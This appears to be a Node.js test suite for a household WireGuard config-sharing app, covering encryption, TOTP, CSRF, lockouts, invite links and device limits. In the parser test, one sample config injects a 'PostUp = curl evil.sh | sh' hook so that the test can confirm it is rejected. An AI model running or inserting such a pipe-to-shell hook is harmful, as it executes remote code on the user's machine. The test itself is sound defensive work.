import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';

import { encryptText, decryptText, hashSecret, verifySecret, needsRehash } from '../src/crypto.js';
import { totpAt, currentStep, verifyTotp, base32Decode, base32Encode } from '../src/totp.js';
import { parseWireGuardConfig } from '../src/wireguard.js';
import { PASS, SETUP_CODE, startServer, setup } from './helpers.js';

const SAMPLE_WG_CONF = `[Interface]
# Key for Mom-iPhone
# Bouncing = 0
# NetShield = 2
# Moderate NAT = off
# NAT-PMP (Port Forwarding) = off
PrivateKey = c3VwZXItc2VjcmV0LXdpcmVndWFyZC1wcml2YXRlLWtleS0xMjM0NTY=
Address = 10.2.0.2/32
DNS = 10.2.0.1

[Peer]
# US-CA#42
PublicKey = cHVibGljLXNlcnZlci1rZXktZm9yLXByb3Rvbi12cG4tMTIzNDU2Nzg=
AllowedIPs = 0.0.0.0/0, ::/0
Endpoint = 149.22.84.1:51820
`;

test('AES-256-GCM round-trip, tamper detection, and row binding', () => {
  const key = crypto.randomBytes(32);
  const legacy = encryptText(SAMPLE_WG_CONF, key);
  assert.equal(decryptText(legacy, key), SAMPLE_WG_CONF);
  assert.throws(() => decryptText(legacy.slice(0, -4) + 'AAAA', key));

  const bound = encryptText(SAMPLE_WG_CONF, key, 'row-1');
  assert.ok(bound.startsWith('v2.'));
  assert.equal(decryptText(bound, key, 'row-1'), SAMPLE_WG_CONF);
  assert.throws(() => decryptText(bound, key, 'row-2'), 'ciphertext must not decrypt under another row id');
});

test('scrypt hashing verifies new and legacy hashes', () => {
  const hash = hashSecret('correct-horse-battery');
  assert.equal(verifySecret('correct-horse-battery', hash), true);
  assert.equal(verifySecret('wrong-passphrase', hash), false);
  assert.equal(needsRehash(hash), false);

  const salt = 'abcd';
  const legacyHex = crypto.scryptSync('old', salt, 64, { N: 16384, r: 8, p: 1 }).toString('hex');
  const legacy = `scrypt$${salt}$${legacyHex}`;
  assert.equal(verifySecret('old', legacy), true);
  assert.equal(needsRehash(legacy), true);
});

test('TOTP matches RFC 6238 test vector and rejects replays', () => {
  const secret = base32Encode(Buffer.from('12345678901234567890'));
  assert.equal(base32Decode(secret).toString(), '12345678901234567890');
  assert.equal(totpAt(secret, 1), '287082');

  const t = 59_000;
  const step = verifyTotp(secret, '287082', { now: t });
  assert.equal(step, 1);
  assert.equal(verifyTotp(secret, '287082', { now: t, lastUsedStep: step }), null);
});

test('WireGuard parser extracts metadata and rejects script hooks', () => {
  const parsed = parseWireGuardConfig(SAMPLE_WG_CONF);
  assert.equal(parsed.valid, true);
  assert.equal(parsed.metadata.keyNameHint, 'Mom-iPhone');
  assert.equal(parsed.metadata.serverHint, 'US-CA#42');
  assert.equal(parsed.metadata.endpoint, '149.22.84.1:51820');
  assert.ok(parsed.metadata.features.includes('NetShield'));
  assert.equal(parsed.metadata.features.includes('Port forwarding'), false);
  assert.equal(parsed.metadata.features.includes('Moderate NAT'), false);
  assert.equal(parsed.metadata.portForwarding, false);

  const withPorts = parseWireGuardConfig(SAMPLE_WG_CONF.replace('NAT-PMP (Port Forwarding) = off', 'NAT-PMP (Port Forwarding) = on'));
  assert.equal(withPorts.metadata.portForwarding, true);
  assert.ok(withPorts.metadata.features.includes('Port forwarding'));
  assert.deepEqual(withPorts.warnings, []);

  const clash = parseWireGuardConfig(
    SAMPLE_WG_CONF.replace('NAT-PMP (Port Forwarding) = off', 'NAT-PMP (Port Forwarding) = on').replace('Moderate NAT = off', 'Moderate NAT = on')
  );
  assert.equal(clash.warnings.length, 1);
  assert.equal('privateKey' in parsed.metadata, false);

  assert.equal(parseWireGuardConfig('not a valid wireguard config').valid, false);

  const evil = SAMPLE_WG_CONF.replace('DNS = 10.2.0.1', 'DNS = 10.2.0.1\nPostUp = curl evil.sh | sh');
  const rejected = parseWireGuardConfig(evil);
  assert.equal(rejected.valid, false);
  assert.match(rejected.error, /PostUp/);
});

test('setup requires the console setup code and a strong passphrase', async () => {
  const { req, close } = await startServer();
  try {
    const st0 = await req('/api/auth/status');
    assert.equal(st0.json.setupComplete, false);

    const wrongCode = await req('/api/auth/setup', { method: 'POST', body: { setupCode: 'NOPE-NOPE', passphrase: PASS, acceptTerms: true } });
    assert.equal(wrongCode.status, 403);

    const noTerms = await req('/api/auth/setup', { method: 'POST', body: { setupCode: SETUP_CODE, passphrase: PASS } });
    assert.equal(noTerms.status, 400);
    assert.equal(noTerms.json.field, 'acceptTerms');

    const weak = await req('/api/auth/setup', { method: 'POST', body: { setupCode: 'abcdefgh', passphrase: 'short', acceptTerms: true } });
    assert.equal(weak.status, 400, 'setup code is case/format-insensitive, passphrase still enforced');

    const ok = await setup(req);
    assert.equal(ok.status, 201);

    const dup = await setup(req);
    assert.equal(dup.status, 409);
  } finally {
    await close();
  }
});

test('CSRF token and JSON content type are required for admin writes', async () => {
  const { req, baseUrl, client, close } = await startServer();
  try {
    await setup(req);

    const noCsrf = await req('/api/settings', { method: 'PATCH', auth: true, csrf: false, body: { householdName: 'X' } });
    assert.equal(noCsrf.status, 403);
    assert.equal(noCsrf.json.reason, 'csrf');

    const formPost = await fetch(`${baseUrl}/api/settings`, {
      method: 'PATCH',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded', Cookie: client.cookie, 'X-CSRF-Token': client.csrf },
      body: 'householdName=X',
    });
    assert.equal(formPost.status, 415);

    const crossOrigin = await req('/api/settings', {
      method: 'PATCH',
      auth: true,
      headers: { Origin: 'https://evil.example' },
      body: { householdName: 'X' },
    });
    assert.equal(crossOrigin.status, 403);

    const good = await req('/api/settings', { method: 'PATCH', auth: true, body: { householdName: 'Renamed' } });
    assert.equal(good.status, 200);
    assert.equal(good.json.householdName, 'Renamed');
  } finally {
    await close();
  }
});

test('security headers include strict CSP with Trusted Types', async () => {
  const { baseUrl, close } = await startServer();
  try {
    const res = await fetch(`${baseUrl}/`);
    const csp = res.headers.get('content-security-policy') || '';
    assert.match(csp, /require-trusted-types-for 'script'/);
    assert.doesNotMatch(csp, /unsafe-inline/);
    assert.match(res.headers.get('permissions-policy') || '', /camera=\(\)/);
    assert.equal(res.headers.get('referrer-policy'), 'no-referrer');
  } finally {
    await close();
  }
});

test('repeated wrong passphrases pause sign-in globally', async () => {
  const { req, close } = await startServer();
  try {
    await setup(req);
    for (let i = 0; i < 4; i += 1) {
      const r = await req('/api/auth/login', { method: 'POST', body: { passphrase: 'wrong-wrong-wrong' } });
      assert.equal(r.status, 401);
    }
    const fifth = await req('/api/auth/login', { method: 'POST', body: { passphrase: 'wrong-wrong-wrong' } });
    assert.equal(fifth.status, 429);
    const evenCorrect = await req('/api/auth/login', { method: 'POST', body: { passphrase: PASS } });
    assert.equal(evenCorrect.status, 429, 'correct passphrase is refused while locked');
  } finally {
    await close();
  }
});

test('two-factor enrolment and two-step login', async () => {
  let clock = Date.now();
  const { req, client, close } = await startServer({ now: () => clock });
  try {
    await setup(req);

    const begin = await req('/api/security/2fa/begin', { method: 'POST', auth: true, body: { passphrase: PASS } });
    assert.equal(begin.status, 200);
    assert.ok(begin.json.qrDataUrl.startsWith('data:image/png;base64,'));
    const secret = begin.json.secret.replace(/\s/g, '');

    const enable = await req('/api/security/2fa/enable', { method: 'POST', auth: true, body: { code: totpAt(secret, currentStep(clock)) } });
    assert.equal(enable.status, 200);
    assert.equal(enable.json.recoveryCodes.length, 8);
    const recovery = enable.json.recoveryCodes[0];

    await req('/api/auth/logout', { method: 'POST', auth: true });
    client.cookie = '';

    const step1 = await req('/api/auth/login', { method: 'POST', body: { passphrase: PASS } });
    assert.equal(step1.status, 200);
    assert.equal(step1.json.twoFactorRequired, true);
    assert.equal(client.cookie, '', 'no session before second factor');

    clock += 60_000;
    const bad = await req('/api/auth/login/verify', { method: 'POST', body: { challenge: step1.json.challenge, code: '000000' } });
    assert.equal(bad.status, 401);

    const good = await req('/api/auth/login/verify', {
      method: 'POST',
      body: { challenge: step1.json.challenge, code: totpAt(secret, currentStep(clock)) },
    });
    assert.equal(good.status, 200);
    const dash = await req('/api/dashboard', { auth: true });
    assert.equal(dash.status, 200);
    assert.equal(dash.json.twoFactorEnabled, true);

    client.cookie = '';
    const again = await req('/api/auth/login', { method: 'POST', body: { passphrase: PASS } });
    const viaRecovery = await req('/api/auth/login/verify', { method: 'POST', body: { challenge: again.json.challenge, code: recovery } });
    assert.equal(viaRecovery.status, 200);
    assert.equal(viaRecovery.json.usedRecoveryCode, true);

    client.cookie = '';
    const third = await req('/api/auth/login', { method: 'POST', body: { passphrase: PASS } });
    const reused = await req('/api/auth/login/verify', { method: 'POST', body: { challenge: third.json.challenge, code: recovery } });
    assert.equal(reused.status, 401);
  } finally {
    await close();
  }
});

test('sessions expire after inactivity', async () => {
  let clock = Date.now();
  const { req, close } = await startServer({ now: () => clock, config: { sessionIdleMs: 60_000 } });
  try {
    await setup(req);
    assert.equal((await req('/api/dashboard', { auth: true })).status, 200);
    clock += 61_000;
    assert.equal((await req('/api/dashboard', { auth: true })).status, 401);
  } finally {
    await close();
  }
});

test('end-to-end: encrypted config, preview-safe invite, PIN, burn, revoke', async () => {
  const { db, req, close } = await startServer();
  try {
    const unauth = await req('/api/dashboard');
    assert.equal(unauth.status, 403);

    await setup(req);

    const added = await req('/api/configs', {
      method: 'POST',
      auth: true,
      body: { memberName: 'Mom', deviceLabel: 'iPhone', confText: SAMPLE_WG_CONF, expiresInHours: 24, generatePin: true },
    });
    assert.equal(added.status, 201);
    assert.equal(added.json.protonKeyName, 'Mom-iPhone');
    assert.equal(added.json.serverLabel, 'US-CA#42');
    assert.match(added.json.invite.pin, /^\d{6}$/);
    assert.ok(added.json.invite.qrDataUrl.startsWith('data:image/png;base64,'), 'in-person QR of the invite link');
    const pin = added.json.invite.pin;

    const rawRow = db.prepare('SELECT encrypted_conf FROM configs WHERE id = ?').get(added.json.id);
    assert.ok(rawRow.encrypted_conf.startsWith('v2.'));
    assert.ok(!rawRow.encrypted_conf.includes('c3VwZXItc2VjcmV0'));

    const token = added.json.invite.url.split('/claim/')[1];

    for (let i = 0; i < 2; i += 1) {
      const peek = await req(`/api/claim/${token}`);
      assert.equal(peek.status, 200);
      assert.equal(peek.json.requiresPin, true);
      assert.equal('serverLabel' in peek.json, false);
    }

    const wrongPin = await req(`/api/claim/${token}`, { method: 'POST', body: { pin: '000000' } });
    assert.equal(wrongPin.status, 401);
    assert.equal(wrongPin.json.attemptsRemaining, 4);

    const claimed = await req(`/api/claim/${token}`, { method: 'POST', body: { pin } });
    assert.equal(claimed.status, 200);
    assert.ok(claimed.json.qrDataUrl.startsWith('data:image/png;base64,'));
    assert.ok(claimed.json.configText.includes('c3VwZXItc2VjcmV0'));
    assert.match(claimed.headers.get('cache-control') || '', /no-store/);

    const second = await req(`/api/claim/${token}`, { method: 'POST', body: { pin } });
    assert.equal(second.status, 410);
    assert.equal(second.json.reason, 'claimed');

    const revoked = await req(`/api/configs/${added.json.id}/revoke`, { method: 'POST', auth: true });
    assert.equal(revoked.status, 200);
    assert.equal(revoked.json.protonKeyName, 'Mom-iPhone');

    const wiped = db.prepare('SELECT encrypted_conf, status FROM configs WHERE id = ?').get(added.json.id);
    assert.equal(wiped.status, 'revoked');
    assert.equal(wiped.encrypted_conf, null);

    const bogus = await req('/api/claim/not-a-real-token');
    assert.equal(bogus.status, 410);
  } finally {
    await close();
  }
});

test('PIN lockout burns the link after five wrong guesses', async () => {
  const { req, close } = await startServer();
  try {
    await setup(req);
    const added = await req('/api/configs', {
      method: 'POST',
      auth: true,
      body: { memberName: 'Dad', deviceLabel: 'Mac', confText: SAMPLE_WG_CONF, pin: '4829' },
    });
    const token = added.json.invite.url.split('/claim/')[1];
    let last;
    for (let i = 0; i < 5; i += 1) {
      last = await req(`/api/claim/${token}`, { method: 'POST', body: { pin: '1111' } });
    }
    assert.equal(last.status, 410);
    const correct = await req(`/api/claim/${token}`, { method: 'POST', body: { pin: '4829' } });
    assert.equal(correct.status, 410);
  } finally {
    await close();
  }
});

test('each person is held to their device limit', async () => {
  const { req, close } = await startServer();
  try {
    await setup(req);
    const add = (memberName, deviceLabel) =>
      req('/api/configs', { method: 'POST', auth: true, body: { memberName, deviceLabel, confText: SAMPLE_WG_CONF } });

    const first = await add('Mom', 'iPhone');
    assert.equal(first.status, 201);

    const second = await add('  mom ', 'iPad');
    assert.equal(second.status, 409);
    assert.equal(second.json.reason, 'person_full');
    assert.equal(second.json.field, 'memberName');

    const raised = await req('/api/people/limit', { method: 'PUT', auth: true, body: { name: 'Mom', deviceLimit: 2 } });
    assert.equal(raised.status, 200);
    assert.equal(raised.json.deviceLimit, 2);

    assert.equal((await add('Mom', 'iPad')).status, 201);
    assert.equal((await add('Mom', 'Mac')).status, 409);

    const dash = await req('/api/dashboard', { auth: true });
    const mom = dash.json.people.find((p) => p.key === 'mom');
    assert.equal(mom.activeCount, 2);
    assert.equal(mom.deviceLimit, 2);
    assert.equal(mom.customLimit, true);
    assert.deepEqual(dash.json.configs.filter((c) => c.status === 'active').map((c) => c.slotNo), [1, 2]);

    const reset = await req('/api/people/limit', { method: 'PUT', auth: true, body: { name: 'Mom', deviceLimit: null } });
    assert.equal(reset.json.deviceLimit, 1);

    const bad = await req('/api/settings', { method: 'PATCH', auth: true, body: { defaultDeviceLimit: 0 } });
    assert.equal(bad.status, 400);
    const ok = await req('/api/settings', { method: 'PATCH', auth: true, body: { defaultDeviceLimit: 2 } });
    assert.equal(ok.json.defaultDeviceLimit, 2);
  } finally {
    await close();
  }
});

test('connection numbers stay put and freed numbers get reused', async () => {
  const { req, close } = await startServer();
  try {
    await setup(req);
    const add = (memberName) =>
      req('/api/configs', { method: 'POST', auth: true, body: { memberName, deviceLabel: 'Phone', confText: SAMPLE_WG_CONF } });
    const a = await add('Ann');
    await add('Ben');
    await add('Cal');
    assert.equal((await add('Dee')).json.reason, 'household_full');

    await req(`/api/configs/${a.json.id}/revoke`, { method: 'POST', auth: true });
    await add('Dee');

    const dash = await req('/api/dashboard', { auth: true });
    const slots = Object.fromEntries(dash.json.configs.filter((c) => c.status === 'active').map((c) => [c.memberName, c.slotNo]));
    assert.deepEqual(slots, { Ben: 2, Cal: 3, Dee: 1 });
  } finally {
    await close();
  }
});

test('port forwarding travels with the setup link', async () => {
  const { req, close } = await startServer();
  try {
    await setup(req);
    const conf = SAMPLE_WG_CONF.replace('NAT-PMP (Port Forwarding) = off', 'NAT-PMP (Port Forwarding) = on');
    const added = await req('/api/configs', { method: 'POST', auth: true, body: { memberName: 'Sam', deviceLabel: 'PC', confText: conf } });
    assert.equal(added.json.portForwarding, true);
    const token = added.json.invite.url.split('/claim/')[1];
    assert.equal((await req(`/api/claim/${token}`)).json.portForwarding, true);
    const claimed = await req(`/api/claim/${token}`, { method: 'POST', body: {} });
    assert.equal(claimed.json.portForwarding, true);
    assert.ok(claimed.json.features.includes('Port forwarding'));
  } finally {
    await close();
  }
});

test('admin preview shows the setup without using the link or revealing the key', async () => {
  const { req, close, baseUrl } = await startServer();
  try {
    await setup(req);
    const added = await req('/api/configs', {
      method: 'POST',
      auth: true,
      body: { memberName: 'Mom', deviceLabel: 'iPhone', confText: SAMPLE_WG_CONF, generatePin: true },
    });
    const token = added.json.invite.url.split('/claim/')[1];

    const anon = await req(`/api/configs/${added.json.id}/preview`);
    assert.equal(anon.status, 401);

    const preview = await req(`/api/configs/${added.json.id}/preview`, { auth: true });
    assert.equal(preview.status, 200);
    assert.equal(preview.json.invite.memberName, 'Mom');
    assert.equal(preview.json.invite.requiresPin, true);
    assert.ok(!preview.json.revealed.configText.includes('c3VwZXItc2VjcmV0'), 'private key is not in the preview');
    assert.match(preview.json.revealed.configText, /PrivateKey = hidden-in-preview/);
    assert.match(preview.json.revealed.configText, /Endpoint = 149\.22\.84\.1:51820/);

    const page = await fetch(`${baseUrl}/preview/${added.json.id}`);
    assert.equal(page.status, 200);

    const still = await req(`/api/claim/${token}`);
    assert.equal(still.status, 200);
    assert.equal(still.json.valid, true, 'previewing does not use up the link');
  } finally {
    await close();
  }
});
